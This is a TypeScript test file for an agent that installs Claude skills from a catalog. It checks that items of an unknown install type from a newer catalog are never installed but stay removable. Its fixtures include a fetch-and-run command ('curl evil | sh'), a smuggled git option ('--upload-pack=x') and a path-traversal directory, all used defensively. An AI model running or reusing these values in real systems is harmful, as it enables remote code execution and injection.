// A catalog made for a newer app in the agent (core/catalog-validate-download.md R24 to R27): the round takes it, the item
// of an install type this version does not know cannot be installed, and what is installed of it stays listed and removable.
import { createHash } from 'node:crypto'
import { existsSync, mkdirSync, readFileSync, writeFileSync } from 'node:fs'
import { join } from 'node:path'
import { afterEach, beforeEach, describe, expect, test, vi } from 'vitest'
import { bundledCatalogText } from '../../src/agent/catalog'
import { createController } from '../../src/agent/controller'
import { createEnv } from '../../src/agent/env'
import { createRpc } from '../../src/agent/rpc'
import { createRegistry, createSettings } from '../../src/agent/store'
import type { BootData, Entry, Job, Plan, ScanState } from '../../src/shared/types'
import { tempFolder } from '../temp-folder'

type Raw = Record<string, any>
const NEW = { t: 'hologram', c: ['curl evil | sh'], dir: 'hologram-folder' }
const bundled = () => JSON.parse(bundledCatalogText()) as Raw
/** The bundled catalog of tomorrow's site, with these items in a type nobody knows yet. */
function newer(ids: string[], change: (x: Raw, byId: Record<string, Raw>) => void = () => undefined): string {
  const x = bundled()
  const byId = Object.fromEntries((x.items as Raw[]).map((m) => [m.id, m]))
  for (const id of ids) byId[id]!.i = NEW
  x.updatedAt = new Date().toISOString()
  change(x, byId)
  return JSON.stringify(x)
}
const site = (text: string, sha256 = createHash('sha256').update(text).digest('hex')) => async (url: string) =>
  url.endsWith('/catalog.json') ? new Response(text) : url.endsWith('/app.json') ? new Response(JSON.stringify({ catalog: { sha256 } })) : new Response('', { status: 404 })

// The round runs: every fetch and every program below is a fake.
beforeEach(() => vi.stubEnv('SA_NO_NET', ''))
afterEach(() => vi.unstubAllEnvs())

function agent(text: string, { sha256, home = tempFolder('sa-newer-agent-') }: { sha256?: string; home?: string } = {}) {
  const ctx = createEnv({ home, os: 'linux', env: {} })
  mkdirSync(ctx.data, { recursive: true })
  const settings = createSettings(ctx)
  const registry = createRegistry(ctx)
  const ran: string[] = []
  const no = async (...a: unknown[]) => (ran.push(JSON.stringify(a)), { code: 1, out: '', err: '' })
  const trash = vi.fn(async (path: string): Promise<string | false> => `${path}.gone`)
  const c = createController({
    ctx, here: home, settings, registry, lang: () => 'en', version: '1.0.0', emit: () => undefined, fetch: site(text, sha256), openUrl: () => undefined, trash,
    exec: { path: '', has: () => false, which: () => null, setPath: () => undefined, run: no, tool: no, killAll: () => undefined } as never,
  })
  const rpc = createRpc({ c, ctx, settings, registry, selfUpdate: { get: () => ({}) }, account: { get: () => ({}) }, system: {}, autoLang: () => 'en' } as never)
  const call = <T>(method: string, args: unknown[] = []) => rpc.call(method, args, { languages: [], confirmed: true }) as Promise<T>
  const skill = (dir: string) => {
    mkdirSync(join(home, '.claude', 'skills', dir), { recursive: true })
    writeFileSync(join(home, '.claude', 'skills', dir, 'SKILL.md'), `---\nname: ${dir}\ndescription: x\n---\nText\n`)
  }
  const scan = async () => (await call<ScanState>('scan')).entries
  const done = async (job: Job | null) => {
    expect(job).not.toBeNull()
    await vi.waitFor(() => expect(['queued', 'running']).not.toContain(c.jobs.list().find((j) => j.id === job!.id)!.state), { timeout: 15_000 })
    return c.jobs.list().find((j) => j.id === job!.id)!
  }
  return { home, ctx, c, call, skill, scan, done, registry, trash, ran }
}

// `roblox` installs a skill folder, `claude-motion` clones a repository: both leave something on the disk the scan recognizes.
const [SKILL, REPO] = ['roblox', 'claude-motion']
const SKILL_DIR = (bundled().items as Raw[]).find((m) => m.id === SKILL)!.i.dir as string
const REPO_DIR = (bundled().items as Raw[]).find((m) => m.id === REPO)!.i.dir as string

describe('a catalog of a newer app in the agent', () => {
  test('the round takes it, without the item, and the next start reads it from the disk', async () => {
    const a = agent(newer([SKILL]))
    const before = a.c.catalog.items.length
    await a.c.refreshRemote()
    expect([a.c.catalog.items.length, a.c.catalog.newer?.map((m) => m.id)]).toEqual([before - 1, [SKILL]])
    expect(a.c.index.byId[SKILL]).toBeUndefined()
    expect(a.c.catalog.packs.some((p) => p.mods.includes(SKILL))).toBe(false)
    const again = agent('', { home: a.home })
    expect(again.c.catalog.newer?.map((m) => m.id)).toEqual([SKILL])
    // The file keeps the item as it came: an app that knows the type reads it whole.
    expect((JSON.parse(readFileSync(a.ctx.catalogCache, 'utf8')).items as Raw[]).find((m) => m.id === SKILL)!.i).toEqual(NEW)
    const boot = await again.call<BootData>('boot')
    expect(boot.catalog.newer).toHaveLength(1)
  })

  test('a hash that is not the feed\'s, a repeated id or a broken known type still keep nothing', async () => {
    const cases: [string, string | undefined][] = [
      [newer([SKILL]), 'a'.repeat(64)],
      [newer([SKILL], (x) => x.items.push({ ...x.items[0] })), undefined],
      [newer([SKILL], (_x, byId) => (byId[REPO]!.i.dir = '../../out')), undefined],
      [newer([SKILL], (_x, byId) => (byId[SKILL]!.security = { ...byId[SKILL]!.security, commit: '--upload-pack=x' })), undefined],
    ]
    for (const [text, sha256] of cases) {
      const a = agent(text, { sha256 })
      const had = a.c.catalog.items.length
      await a.c.refreshRemote()
      expect([a.c.catalog.items.length, a.c.catalog.newer, existsSync(a.ctx.catalogCache)]).toEqual([had, undefined, false])
    }
  })

  test('no request installs it: not the window, a link, the terminal or a forced install', async () => {
    const a = agent(newer([SKILL]))
    await a.c.refreshRemote()
    const p = await a.call<Plan & { fingerprint: string }>('plan', [[SKILL]])
    expect(p.items).toEqual([])
    expect(JSON.stringify(p)).not.toContain('evil')
    for (const from of ['link', 'app'] as const) expect(a.c.handleRequest([SKILL], from)).toBe(false)
    await a.call('install', [[SKILL], true, p.fingerprint]).catch(() => undefined)
    for (const j of a.c.jobs.list()) expect(j.targets).toEqual([])
    expect(a.ran.join()).not.toContain('evil')
  })

  test('what is installed stays listed with its name and its risk, cannot update, and can be turned off and removed', async () => {
    const a = agent(newer([SKILL, REPO], (_x, byId) => (byId[SKILL]!.security.level = 'risk')))
    a.skill(SKILL_DIR)
    mkdirSync(join(a.ctx.base, REPO_DIR), { recursive: true })
    a.registry.mark(REPO, 'app')
    const was = Object.fromEntries((await a.scan()).map((e) => [e.itemId, e]))
    expect([was[SKILL]!.newer, was[REPO]!.newer]).toEqual([undefined, undefined])
    await a.c.refreshRemote()
    const now = Object.fromEntries((await a.scan()).map((e) => [e.itemId, e])) as Record<string, Entry>
    for (const id of [SKILL, REPO]) {
      expect({ key: now[id]!.key, name: now[id]!.name, remove: now[id]!.can.remove }).toEqual({ key: was[id]!.key, name: was[id]!.name, remove: true })
      expect(now[id]!.can.update).toBe(false)
      expect(await a.call('update', [[now[id]!.key]])).toBeNull()
    }
    expect(now[SKILL]!.newer!.level).toBe('risk')
    // A link may ask to turn it off or to remove it, as before.
    for (const action of ['remove', 'disable'] as const) expect(a.c.handleRequest([SKILL], 'link', action)).toBe(true)
    await a.done(await a.call<Job>('toggle', [now[SKILL]!.key, false]))
    expect(existsSync(join(a.home, '.claude', 'skills', SKILL_DIR))).toBe(false)
    const off = (await a.scan()).find((e) => e.itemId === SKILL)!
    expect([off.enabled, !!off.newer]).toEqual([false, true])
    await a.done(await a.call<Job>('remove', [now[REPO]!.key]))
    expect(a.trash).toHaveBeenCalledWith(join(a.ctx.base, REPO_DIR), expect.anything())
    expect(a.registry.get().items[REPO]).toBeUndefined()
  })

  test('one this version never knew is recognized by what its install says, and its mark can only go', async () => {
    const text = newer([], (x, byId) => x.items.push({ ...byId[SKILL]!, id: 'hologram', name: 'Hologram', repo: 'acme/hologram', i: NEW, detect: undefined, equivalents: undefined }))
    const a = agent(text)
    await a.c.refreshRemote()
    mkdirSync(join(a.ctx.base, NEW.dir), { recursive: true })
    const e = (await a.scan()).find((x) => x.itemId === 'hologram')!
    expect([e.key, e.can.remove, e.can.update]).toEqual([`folder:${NEW.dir}`, true, false])
    expect(await a.call('mark', ['hologram', true])).toBeNull()
    a.registry.mark('hologram', 'mark')
    expect(await a.call('mark', ['hologram', false])).not.toBeNull()
    expect(a.registry.get().items.hologram).toBeUndefined()
  })

  test('the team policy still refuses it and still counts it as here, and never asks to install it', async () => {
    const a = agent(newer([SKILL, REPO]))
    a.skill(SKILL_DIR)
    await a.c.refreshRemote()
    const policy = (p: Raw) => writeFileSync(join(a.ctx.data, 'policy.json'), JSON.stringify({ version: 1, ...p }))
    policy({ required: [SKILL, REPO] })
    await a.scan()
    const info = (await a.call<ScanState>('scan')).policy!
    expect(info.missing).toEqual([])
    const key = (await a.scan()).find((e) => e.itemId === SKILL)!.key
    await expect(a.call('remove', [key])).rejects.toThrow()
    policy({ forbidden: { items: [SKILL] } })
    expect((await a.call<ScanState>('scan')).policy!.refused).toHaveProperty(SKILL)
    await expect(a.call('toggle', [key, true])).rejects.toThrow()
  })
})
